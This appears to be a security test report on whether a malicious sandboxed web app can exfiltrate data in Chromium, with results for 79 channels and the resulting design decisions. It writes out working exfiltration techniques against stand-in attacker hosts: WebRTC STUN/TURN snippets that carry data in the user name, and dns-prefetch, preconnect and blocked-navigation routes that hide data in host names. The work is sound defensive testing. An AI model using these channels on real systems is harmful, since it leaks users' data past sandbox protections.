# Q4 in Chromium: does a malicious app get data out?

Spike result · 5 Dec 2026 · covers question 4 of the [packaging spike](../packaging.md) in Chromium on Linux only; iPhone Safari is still to do

## Answer

**No, not fully.** The CSP and the sandbox stop every request, load, pop-up, top-level navigation, external scheme and download we tried, in both frame setups, except three we could not observe (plain-HTTP `fetch`, `attributionsrc` and a `<meta>` CSP's `report-uri`; see the table). But data still gets out in two ways that neither covers:

1. **WebRTC** (expected): a peer connection looks up the attacker's STUN or TURN host name and sends UDP to it. With TURN, the app's chosen user name, and so any data, arrives at the attacker's server.
2. **Host names** (not expected): Chromium resolves, and often opens a TLS connection to, a host the app names even when the request itself is blocked. That happens for `dns-prefetch` and `preconnect` links, for frame navigations that `frame-src` then blocks (a nested iframe, `location =`, meta refresh, a form post with `allow-forms`), and when the user taps a link whose navigation the sandbox then blocks. The path, query and body never leave, but the host name does, and a host name can carry data (`<data>.attacker.example`): the attacker reads it from their DNS server or the TLS SNI.

The two setups behave the same. `allow-modals` opens no channel. `allow-forms` adds one more route to the host-name leak (details below). The two mitigations tried, CSP `webrtc 'block'` and `X-DNS-Prefetch-Control: off`, do nothing in Chromium 158.

So, under the plan's pass rule ("every channel is either blocked or written up as a known gap with a mitigation"), question 4 does not pass as the design stands: the Security model's claim that "the CSP stops it sending data out" is false in Chromium for a determined app. See [What it means for the design](#what-it-means-for-the-design).

## What was tested

- **Browser:** Playwright 1.63.0's full Chromium 158.0.8127.36 (`channel: 'chromium'`, new headless mode) on Linux, through Node and `require('playwright')`. No Google Chrome, WebKit or Firefox in this container. Playwright's `--disable-popup-blocking`, `--disable-background-networking` and `--disable-features` (third-party storage partitioning, HTTPS upgrades, optimisation hints and others) are dropped, so Chromium runs closer to its defaults; each run records Chromium's command line. The recorded runs also dropped `--disable-field-trial-config`, which turned on Chromium's field-trial testing config, a set of trial features stable Chrome does not use; the script now keeps that switch. The earlier full run, which kept it, found the same leaks, so the result does not depend on it.
- **Server:** `spikes/packaging/`, on loopback only, serving the plan's headers word for word on `https://*.spike.test:8443`. Wrapper on `malicious.spike.test`; app frame on `malicious-app.spike.test` in setup (b) and at `malicious.spike.test/app/` in setup (a).
- **Attacker:** `attacker.test` and `*.attacker.test`, a different site from the apps, with its own certificate and HTTP/1.1 only, so Chromium cannot reuse an app's connection or one attacker host's connection for another, and each attacker host shows up as its own TLS handshake. It logs every request (HTTPS, plus plain HTTP on 8080) and the SNI of every handshake. UDP listeners log every packet: 3478 answers STUN, 3479 acts as a TURN server far enough to get the user name (it answers the first Allocate with 401, realm and nonce, then logs the USERNAME of the next), and 8443 catches QUIC.
- **Malicious app:** [`testdata/malicious/malicious.html`](../../../testdata/malicious/malicious.html), 79 channels covering the plan's list, plus one (backup from another window) driven from an attacker page. One channel per page load; each runs on a mouse click in the frame (so it has user activation), and the `-tap` channels show a link that the script clicks as a user would. Everything it sends carries a token `leak-<run>-<channel>` in the host name, path, query, body or TURN user name.
- **DNS:** our own resolver logs every query. Chromium is pointed at it by running the script in a private mount namespace whose `/etc/resolv.conf` says `nameserver 127.0.0.1`, so Chromium's own DNS client sends every lookup, including `dns-prefetch`, to it. Chromium's net log (`--log-net-log`) is kept as a second record of every resolution and connection.
- **Runs:** the control (the app at top level with no sandbox and no CSP), (a), (b), (b) with `allow-forms allow-modals`, (a) with `allow-forms allow-modals`, and a separate run of the leaking channels with the two mitigations.
- **Control checks:** before each run, an attacker page outside the sandbox fetches, dns-prefetches, preconnects and opens a WebRTC connection with its own tokens. All five logs (HTTP, DNS, TLS, UDP, net log) saw it in every run; a run whose check misses a log would have all its "blocked" cells downgraded to "not proven". Separately, the control run shows each channel itself reaching the logs when nothing blocks it; a channel counts as blocked only if the control saw it.
- **Browser checks per channel:** the top page's URL, pop-ups, downloads (and their file names), dialogs, Chromium's navigation events (CDP) and console messages. External schemes leave no network trace, so for them "blocked" also needs Chromium's own console message saying it blocked the navigation.

## How to rerun

As root (the mount namespace and port 53 need it), with Go, Node and Playwright 1.63 with its Chromium installed:

```sh
cd spikes/packaging
node scripts/q4.js                                     # control, (a), (b) and both token variants; about 20 minutes
node scripts/q4.js --runs none,b-hardened \
  --channels fetch,dns-prefetch,preconnect,iframe,nav-self,meta-refresh,form-self,nav-top-tap,link-blank-tap,webrtc,webrtc-turn
```

Each run writes `results/q4-<time>/results.md` (the table plus the evidence for every cell), `results.json`, the raw logs and one net log per run; `results/` is not committed. The two runs quoted here are kept, trimmed, in [`q4-chromium-evidence/`](q4-chromium-evidence/): [the full run](q4-chromium-evidence/full-run-2026-12-05T12-50.md) (`results/q4-2026-12-05T12-50-46-729Z`) and [the mitigations run](q4-chromium-evidence/mitigations-run-2026-12-05T13-09.md) (`results/q4-2026-12-05T13-09-30-854Z`). See also the [spike code README](../../../spikes/packaging/README.md).

## Results

"Blocked" means nothing with the channel's token reached the attacker, DNS, TLS, UDP or net logs, the top page stayed put, no pop-up opened and the app saved no file, while the control saw the channel. "Host name leaks" means DNS (and for most, a TLS handshake) for the token's host, but no request. "Not proven" means a silent log proves nothing, because the control run did not see the channel either, the run's control check missed a log, there was no control run, or, for an external scheme, Chromium logged no block message.

| Group | Channel | Control | (a) | (b) | (b) + forms, modals | (a) + forms, modals | What blocked it |
| --- | --- | --- | --- | --- | --- | --- | --- |
| Requests | `fetch` (POST body) | seen | blocked | blocked | blocked | blocked | CSP `connect-src` |
| Requests | XHR | seen | blocked | blocked | blocked | blocked | `connect-src` |
| Requests | `sendBeacon` | seen | blocked | blocked | blocked | blocked | `connect-src` |
| Requests | WebSocket | seen | blocked | blocked | blocked | blocked | `connect-src` |
| Requests | EventSource | seen | blocked | blocked | blocked | blocked | `connect-src` |
| Requests | `<a ping>` | seen | blocked | blocked | blocked | blocked | `connect-src` |
| Requests | `fetch` to plain HTTP | not seen | not proven | not proven | not proven | not proven | `connect-src` in the sandboxed runs; the control is stopped by mixed-content blocking, so silence proves nothing |
| Requests | `fetch` to an IP address | seen | blocked | blocked | blocked | blocked | `connect-src` |
| Requests | `fetchLater` | seen | blocked | blocked | blocked | blocked | `connect-src` |
| Requests | WebTransport | seen | blocked | blocked | blocked | blocked | `connect-src` |
| Loads | Image beacon | seen | blocked | blocked | blocked | blocked | `img-src` |
| Loads | CSS `url()` | seen | blocked | blocked | blocked | blocked | `img-src` |
| Loads | `@font-face` | seen | blocked | blocked | blocked | blocked | `font-src` |
| Loads | `@import` | seen | blocked | blocked | blocked | blocked | `style-src-elem` (from `style-src`) |
| Loads | `<link rel=stylesheet>` | seen | blocked | blocked | blocked | blocked | `style-src-elem` (from `style-src`) |
| Loads | `<script src>` | seen | blocked | blocked | blocked | blocked | `script-src` |
| Loads | `import()` | seen | blocked | blocked | blocked | blocked | `script-src` |
| Loads | `<link rel=prefetch>` | seen | blocked | blocked | blocked | blocked | `default-src` |
| Loads | `<link rel=preload>` | seen | blocked | blocked | blocked | blocked | `connect-src` |
| Loads | Speculation rules prefetch | seen | blocked | blocked | blocked | blocked | Not found: no CSP report or console message; cause not checked |
| Loads | `<object>` | seen | blocked | blocked | blocked | blocked | `object-src` |
| Loads | `<embed>` | seen | blocked | blocked | blocked | blocked | `object-src` |
| Loads | Nested `<iframe>` | seen | **host name leaks** | **host name leaks** | **host name leaks** | **host name leaks** | `frame-src 'none'` stops the request, after DNS and TLS |
| Loads | `<video>`, `<audio>` | seen | blocked | blocked | blocked | blocked | `media-src` (from `default-src`) |
| Loads | SVG `<image>` | seen | blocked | blocked | blocked | blocked | `img-src` |
| Loads | `attributionsrc` | not seen | not proven | not proven | not proven | not proven | API inactive in this build |
| Loads | `fetch` from a blob: worker | seen | blocked | blocked | blocked | blocked | Creating the worker is blocked (no `blob:` in `script-src`) |
| Loads | `report-uri` in a `<meta>` CSP | not seen | not proven | not proven | not proven | not proven | Ignored in `<meta>` (as specified), even in the control |
| DNS | `<link rel=dns-prefetch>` | seen | **host name leaks** | **host name leaks** | **host name leaks** | **host name leaks** | Not covered by CSP |
| DNS | `<link rel=preconnect>` | seen | **host name leaks** | **host name leaks** | **host name leaks** | **host name leaks** | Not covered by CSP |
| Navigation | `location =` in the frame | seen | **host name leaks** | **host name leaks** | **host name leaks** | **host name leaks** | Wrapper `frame-src`, after DNS and TLS |
| Navigation | Meta refresh in the frame | seen | **host name leaks** | **host name leaks** | **host name leaks** | **host name leaks** | Wrapper `frame-src`, after DNS and TLS |
| Navigation | `top.location =` | seen | blocked | blocked | blocked | blocked | Sandbox |
| Navigation | `target=_top` link, clicked in script | seen | blocked | blocked | blocked | blocked | Sandbox |
| Navigation | `target=_top` link, tapped | seen | **host name leaks** | **host name leaks** | **host name leaks** | **host name leaks** | Sandbox, after a preconnect on the click |
| Navigation | `window.open` | seen | blocked | blocked | blocked | blocked | Sandbox |
| Navigation | `target=_blank` link, clicked in script | seen | blocked | blocked | blocked | blocked | Sandbox |
| Navigation | `target=_blank` link, tapped | seen | **host name leaks** | **host name leaks** | **host name leaks** | **host name leaks** | Sandbox, after a preconnect on the click |
| Navigation | Form post, same frame | seen | blocked | blocked | **host name leaks** | **host name leaks** | Sandbox without `allow-forms`; with it, `form-action 'none'` and `frame-src`, after DNS and TLS |
| Navigation | Form post, `target=_blank` | seen | blocked | blocked | blocked | blocked | Sandbox |
| Navigation | Form post, `target=_top` | seen | blocked | blocked | blocked | blocked | Sandbox |
| Schemes | `mailto:`, `sms:`, `tel:`, `snugleak:` × 5 ways (20 channels) | seen | blocked | blocked | blocked | blocked | In the frame: wrapper `frame-src` ("Framing '' violates … frame-src …"). Top page: sandbox ("Unsafe attempt to initiate navigation …") |
| Other | WebRTC with STUN | seen | **LEAKS** | **LEAKS** | **LEAKS** | **LEAKS** | Nothing: host name and UDP reach the attacker |
| Other | WebRTC with TURN | seen | **LEAKS** | **LEAKS** | **LEAKS** | **LEAKS** | Nothing: the app's TURN user name (the payload) reaches the attacker |
| Other | Download (blob: and data: links) | seen | blocked | blocked | blocked | blocked | Sandbox (no `allow-downloads`) |
| Other | `postMessage` to parent and top | n/a | ignored | ignored | ignored | ignored | Wrapper: "not a backup message" |
| Other | Remove own sandbox | n/a | blocked | blocked | blocked | blocked | `frameElement` is null; `parent.document` throws |
| Other | `document.domain = 'spike.test'` | n/a | blocked | blocked | blocked | blocked | Setter throws |
| Modals | `alert`, `confirm`, `prompt` | shown | suppressed | suppressed | shown | shown | Without `allow-modals`: "Ignored call to 'alert()'. The document is sandboxed …". With it, the dialog shows and nothing leaks |
| Modals | `print()` | not ignored | suppressed | suppressed | not ignored | not ignored | Without `allow-modals`: "Ignored call to 'print()'". With it the call goes through, but headless Chromium shows no print dialog |
| Backup | Well-formed backup after a tap | n/a | saved | saved | saved | saved | (Control for the bridge: one file, the wrapper's name and type) |
| Backup | Not JSON | n/a | blocked | blocked | blocked | blocked | Wrapper: "not JSON" |
| Backup | Over 1 MiB | n/a | blocked | blocked | blocked | blocked | Wrapper: "over the size limit" |
| Backup | Own file name and type | n/a | blocked | blocked | blocked | blocked | Saved, but as `malicious-backup-<date>.json` with type `application/json` |
| Backup | 20 saves from one tap | n/a | blocked | blocked | blocked | blocked | 1 saved, 19 "already saved for this activation" |
| Backup | Sent 6 s after the tap | n/a | blocked | blocked | blocked | blocked | Wrapper: "no user activation" |
| Backup | Sent from another window | n/a | blocked | blocked | blocked | blocked | Wrapper: "source is not the app frame"; framing the wrapper blocked by `frame-ancestors 'none'` |

**Update (9 Dec 2026, backup spike):** the backup limit is now 5 MiB, so the "Over 1 MiB" message became 6 MiB. The seven backup channels were re-run twice in (b), with the same results both times. `spikes/packaging/results/q4-2026-12-09T20-52-18-587Z` used the backup spike's first wrapper (fallback mode added, still 1 MiB and UTC dates, with the 2 MiB message). `…T21-16-23-212Z` used the final wrapper (5 MiB, local-date names, with the 6 MiB message). Neither is committed; see the [backup results](backup-chromium.md).

The five ways for each scheme: `location =` in the frame, a link clicked in script, a tapped link, `top.location =`, and a tapped `target=_top` link. In the control, `mailto:` launched the system handler ("Launched external handler for 'mailto:leak-…'"); `sms:`, `tel:` and the custom scheme started a navigation to the scheme (seen as a CDP navigation event) but had no handler installed in the container. In the sandboxed runs every scheme channel had one of the two block messages above. The "Framing ''" message blanks the URL, so it is tied to its channel by page (one channel per page load), not by token.

## The leaks and their evidence

All entries are from the full run (`full-run-2026-12-05T12-50.md`); setup (b) is quoted, and (a) and the token variants show the same events with their own tokens.

**WebRTC with STUN.** `new RTCPeerConnection({ iceServers: [{ urls: 'stun:<token>.attacker.test:3478' }] })` and `createOffer`. Resolver: `leak-b-webrtc.attacker.test` type A. UDP log: a 20-byte STUN binding request on port 3478; the app's only ICE server is the token's host, so the packet can only have come from that lookup. No CSP or sandbox message.

**WebRTC with TURN.** The same with `turn:<token>.attacker.test:3479`, user name `<token>`. Resolver: the name (A and AAAA). UDP log: a first Allocate (28 bytes), our 401 challenge, then Allocate requests carrying `USERNAME leak-b-webrtc-turn` (5 per run: the client re-sending the same Allocate, because our server never answers the authenticated one). So an app can send any string it likes as the TURN user name.

**`dns-prefetch`.** `<link rel=dns-prefetch href="//<token>.attacker.test">`. Resolver: `leak-b-dns-prefetch.attacker.test` types A and HTTPS. No connection.

**`preconnect`.** `<link rel=preconnect href="https://<token>.attacker.test:8443">`. Resolver: the name (A and HTTPS); TLS log: a handshake with SNI `leak-b-preconnect.attacker.test`; no HTTP request.

**Blocked frame navigations.** For a nested `<iframe src>`, `location =`, a meta refresh and (with `allow-forms`) a same-frame form post, the console shows the block ("Framing 'https://leak-b-nav-self.attacker.test:8443/' violates … frame-src https://malicious-app.spike.test:8443"; for the form, also a `form-action` CSP report). But the net log shows a browser preconnect first (`HTTP_STREAM_JOB_CONTROLLER is_preconnect: true` for the full URL), the resolver logs the name and the TLS log has a handshake with the token as SNI. No HTTP request arrives.

**Clicked links.** For a `target=_top` or `target=_blank` link to the attacker that the script clicks as a user would, the console shows the sandbox block ("Unsafe attempt to initiate navigation…", "Blocked opening … in a new window because the request was made in a sandboxed frame"), but the net log shows a speculative lookup (`is_speculative: true`) and a preconnect to the link's origin, matching Chromium's preconnect on pointer-down. The same links clicked in script cause no lookup.

**What the host-name leaks carry.** Only the host name: up to 253 characters, any number of names per page (one element each), so in practice any amount of data. On a real device the lookup goes to the device's resolver, which forwards it to the attacker's authoritative DNS server; the TLS handshake only reaches the attacker if the name resolves to them. Through Tailscale, MagicDNS forwards names outside the tailnet to the normal upstream resolvers, so the tailnet does not stop this.

**Mitigations.** In [the mitigations run](q4-chromium-evidence/mitigations-run-2026-12-05T13-09.md), setup (b) with `allow-forms allow-modals`, CSP `webrtc 'block'` and `X-DNS-Prefetch-Control: off` (both headers checked with curl): every leaking channel still leaks. Chromium logs "Unrecognized Content-Security-Policy directive 'webrtc'"; the prefetch header changes nothing for `<link rel=dns-prefetch>` in the frame.

**Earlier runs.** An earlier full run and a mitigations run the same day, with the attacker on `attacker.spike.test` (same site as the apps, one shared certificate) and Playwright's default switches, found the same leaks and blocks; their UDP matching was looser (see below) and they had no TURN or modal channels.

## Token variants

- **`allow-modals`:** without it, Chromium ignores `alert`, `confirm`, `prompt` and `print()` ("Ignored call to …"). With it, `alert`, `confirm` and `prompt` show and nothing reaches any log; `print()` goes through, but headless Chromium shows no print dialog, so the print path itself is untested. `print()` matters because the print dialog can save a PDF: a way to put a file on the device, though only through the user's own choices in the dialog. So `allow-modals` opens no way out on this evidence.
- **`allow-forms`:** form posts to the same frame then get past the sandbox and are stopped by `form-action 'none'` and `frame-src`, after DNS and TLS. That is one more route to the host-name leak that `location =`, a meta refresh and a nested iframe already give without the token. `target=_blank` and `target=_top` posts stay blocked by the sandbox.
- **(a) versus (b):** identical results for every channel.

Whether to allow `allow-forms` is a decision for the user: it opens no new kind of channel, but it does add a route to a leak that is not blocked, and 10 of the 15 sample apps need it to add anything. `allow-modals` adds nothing here. iPhone Safari still has to confirm both.

## What it means for the design

The plan's failure table, row "A channel cannot be blocked": the threat row "A static app sends what you type to an outside server" and the Security model's "the CSP stops it sending data out" change. What the CSP and sandbox do achieve, in Chromium: no request, body, pop-up, top-level navigation, external app launch or file reaches the outside. What they do not: data hidden in host names (DNS, and TLS SNI), and WebRTC, which with TURN carries a payload directly.

Mitigations to weigh (none tested beyond the two that failed):

- **Upload check.** Flag `RTCPeerConnection`, `dns-prefetch` and `preconnect` links, and any outside URL in the file (the sample apps have none except the one Chart.js URL, which is rewritten at upload). This catches apps that do it openly; it cannot catch a deliberately hidden one, because the host name can be built at run time.
- **Reword the promise.** "Apps cannot send your data out" becomes something like "apps cannot load or send anything from the internet; a deliberately malicious app could still leak data through DNS or WebRTC". The tailnet-only reach and per-app origins are unaffected.
- **Browser level.** No web-exposed control was found: Chromium 158 ignores CSP `webrtc` and still prefetches with `X-DNS-Prefetch-Control: off`. Chrome enterprise policies or settings (for example turning off page preloading) could reduce the preconnects on a managed device, but that is not something the store controls on a user's phone.
- **Network level.** A DNS filter on the device that only resolves the tailnet and known names would stop the DNS part, but it would apply to all browsing, not just the apps. Not a v1 option.

The design decision is the user's to make; this spike only shows the gap is real in Chromium.

## Known gaps

- **iPhone Safari and WebKit:** not tested; no WebKit here. The iPhone run needs a real resolver on the LAN: the server has one (`-dns-addr :53 -dns-answer <LAN IP>`, listening on the LAN instead of loopback; it refuses other names, so the phone has no other internet while it uses it), plus the CA at `spikes/packaging/.state/ca.pem` installed as a profile. The leaf certificates do not include the LAN IP, and `fetch-ip` targets `127.0.0.1`, which on the phone is the phone itself.
- **How close this is to a user's Chrome:**
  - Chromium in new headless mode, not branded Chrome with a window; Chrome's own preloading settings and field trials may differ.
  - Running as root, so Playwright adds `--no-sandbox` (Chromium's process sandbox, not the iframe sandbox).
  - The container's Chromium is enterprise-managed (`/etc/chromium/policies/managed/`): an extra trusted CA, a list of distrusted CAs, Encrypted Client Hello off and XSLT off. Being managed also turns off Chromium's automatic DNS over HTTPS. With ECH on, the SNI of the host-name leaks would be encrypted on the wire, but the attacker's own server still sees it.
  - The container's Chromium wrapper adds its own `--disable-features` (some WebUI features, `PreconnectToSearch`, `AutofillServerCommunication`, `NetworkTimeServiceQuerying` and others) and turns off XSLT; recorded in each run's command line.
  - Clicks are mouse clicks, not touch; a phone's tap may trigger the link preconnect differently.
- **Not proven:** plain-HTTP `fetch` (blocked by mixed-content rules before CSP, so the control never sends it either), `attributionsrc` (inactive here) and a `<meta>` CSP's `report-uri` (ignored as specified).
- **UDP matching:** most UDP packets carry no token, so they are matched to the channel by time, from its start to the next channel's start (the last ends when its page closes), never counting a control check's packets. In the sandboxed runs UDP appeared only during the two WebRTC channels, which also had their tokens in DNS and, for TURN, in the user name. In the control, QUIC packets from the WebTransport channel spilled into the next channel's window (image beacon), which does not change any verdict. Earlier runs let the last window run on for a second, so the next run's control packets landed in it; fixed here.
- **Not tried:** a WebRTC data channel to a peer whose details are built into the app; permission prompts (notifications, geolocation), clipboard, Web Share, Push and Background Sync; an app registering its own service worker in (b), or using the injected one; timing or cache side channels; reading another app's storage (that is question 2's storage check).
- **Backup rules:** checked as message handling and downloads in Chromium only.
  - "One save per activation" is approximated as one save per 5-second window while `navigator.userActivation.isActive`, because the wrapper cannot see when the tap happened. Cost: a genuine second tap within 5 seconds is refused, and it relies on Chromium's activation lasting about 5 seconds (Safari's is shorter). The wrapper's own "Save backup" button, the fallback, enforces the rule exactly.
  - In setup (b) the wrapper also checks `event.origin`, but that check cannot be tested on its own while the `event.source` check stands: any message from the frame's window has the frame's origin.
  - Whether the save works without user activation in the top page, and on an iPhone home-screen app, is for the backup part of the spike.
- **For question 2:** in setup (a), Chromium logs "The page requested an origin-keyed agent cluster using the Origin-Agent-Cluster header, but could not be origin-keyed since the origin … had previously been placed in a site-keyed agent cluster" for the app document. It changed no Q4 result, but Q2 should check what it means for isolation in (a).
- **Certificates:** service workers register on both origins only because the leaf certificates are trusted by their SPKI hashes (`--ignore-certificate-errors-spki-list`); with Playwright's `ignoreHTTPSErrors` they fail with "An SSL certificate error occurred when fetching the script".

## Decisions

9 Dec 2026: decided by the user, following the recommendations above, plus one that follows from the evidence:

- **The leaks are handled in two ways.** (a) An upload check flags apps that use WebRTC (`RTCPeerConnection` and similar) or the resource hints `dns-prefetch` and `preconnect`, plus `prefetch` and `prerender` as a precaution (`prefetch` was blocked by `default-src` here; `prerender` was not tested). It catches apps that do this openly, not deliberately hidden code (host names built at run time), and not the other host-name routes (frame navigations, meta refresh, form posts, tapped links), which use no resource hint. The suggestion above to also flag any outside URL in the file (beyond the library allowlist, which covers CDN scripts only) was not part of the decision and is still open. (b) The promise is reworded to say plainly that a deliberately malicious app could still leak data through these routes, in small pieces (each piece up to about 250 characters), but as many as it likes. Network-level controls, such as the store's devices resolving only the tailnet and known names, stay a later option, not v1; they would apply to all browsing on those devices, and would stop the host-name leak and WebRTC by name but not WebRTC to an IP address (untested).
- **`allow-forms` is allowed** in the app frame: 10 of the 15 sample apps need it, and it adds a route to the host-name leak but no new kind of channel.
- **`allow-modals` is also allowed**, because this run found it opens no channel and 7 of the 15 sample apps need it to delete and print. This followed from the evidence rather than a separate choice by the user, who can revisit it.

iPhone Safari still has to confirm both tokens. BRAINSTORM.md's Security model and decisions table record the change.
